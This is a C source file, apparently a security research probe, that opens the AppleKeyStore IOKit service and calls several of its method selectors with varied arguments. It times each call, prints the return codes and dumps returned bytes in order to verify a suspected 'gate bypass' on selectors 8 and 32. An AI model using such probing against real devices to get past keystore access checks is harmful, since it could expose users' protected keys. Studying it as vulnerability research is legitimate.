// Verify sel 8/32 gate bypass with exact calling convention
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <CoreFoundation/CoreFoundation.h>

static uint64_t time_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000 + tv.tv_usec;
}

int main(void) {
    CFMutableDictionaryRef match = IOServiceMatching("AppleKeyStore");
    io_iterator_t iter;
    IOServiceGetMatchingServices(kIOMainPortDefault, match, &iter);
    io_service_t svc = IOIteratorNext(iter);
    IOObjectRelease(iter);
    io_connect_t conn = 0;
    IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (!conn) { printf("Failed\n"); return 1; }
    
    printf("=== Sel 8/32 Gate Bypass Verification ===\n\n");
    
    uint32_t sels[] = {8, 32, 17, 31, 35};
    for (int si = 0; si < 5; si++) {
        uint32_t sel = sels[si];
        printf("--- Selector %u ---\n", sel);
        
        // Test 1: IOConnectCallScalarMethod, 1 scalar, value=1
        {
            uint64_t s[1] = {1};
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallScalarMethod(conn, sel, s, 1, NULL, NULL);
            uint64_t t1 = time_us();
            printf("  ScalarMethod(1, val=1):  kr=0x%08x %5llu us\n", kr, t1-t0);
        }
        
        // Test 2: IOConnectCallMethod, 1 scalar, value=1, no struct
        {
            uint64_t s[1] = {1};
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallMethod(conn, sel, s, 1, NULL, 0, NULL, NULL, NULL, NULL);
            uint64_t t1 = time_us();
            printf("  CallMethod(1, val=1):    kr=0x%08x %5llu us\n", kr, t1-t0);
        }
        
        // Test 3: IOConnectCallScalarMethod, 1 scalar, value=0
        {
            uint64_t s[1] = {0};
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallScalarMethod(conn, sel, s, 1, NULL, NULL);
            uint64_t t1 = time_us();
            printf("  ScalarMethod(1, val=0):  kr=0x%08x %5llu us\n", kr, t1-t0);
        }
        
        // Test 4: IOConnectCallScalarMethod, 0 scalars
        {
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallScalarMethod(conn, sel, NULL, 0, NULL, NULL);
            uint64_t t1 = time_us();
            printf("  ScalarMethod(0):         kr=0x%08x %5llu us\n", kr, t1-t0);
        }
        
        // Test 5: IOConnectCallMethod, 1 scalar val=1 + struct output buffer
        {
            uint64_t s[1] = {1};
            uint8_t out[4096] = {0};
            size_t outSz = sizeof(out);
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallMethod(conn, sel, s, 1, NULL, 0, NULL, NULL, out, &outSz);
            uint64_t t1 = time_us();
            printf("  CallMethod(1)+outStruct: kr=0x%08x %5llu us outSz=%zu\n", kr, t1-t0, outSz);
            if (outSz > 0 && kr != (kern_return_t)0xe00002c2) {
                printf("    OUTPUT: ");
                for (size_t i = 0; i < 32 && i < outSz; i++) printf("%02x", out[i]);
                printf("\n");
            }
        }
        
        // Test 6: IOConnectCallMethod, 1 scalar val=1 + 132B struct input
        {
            uint64_t s[1] = {1};
            uint8_t in[132] = {0};
            uint8_t out[4096] = {0};
            size_t outSz = sizeof(out);
            uint64_t t0 = time_us();
            kern_return_t kr = IOConnectCallMethod(conn, sel, s, 1, in, sizeof(in), NULL, NULL, out, &outSz);
            uint64_t t1 = time_us();
            printf("  CallMethod(1)+132Bin:    kr=0x%08x %5llu us outSz=%zu\n", kr, t1-t0, outSz);
        }
        printf("\n");
    }
    
    IOServiceClose(conn);
    return 0;
}
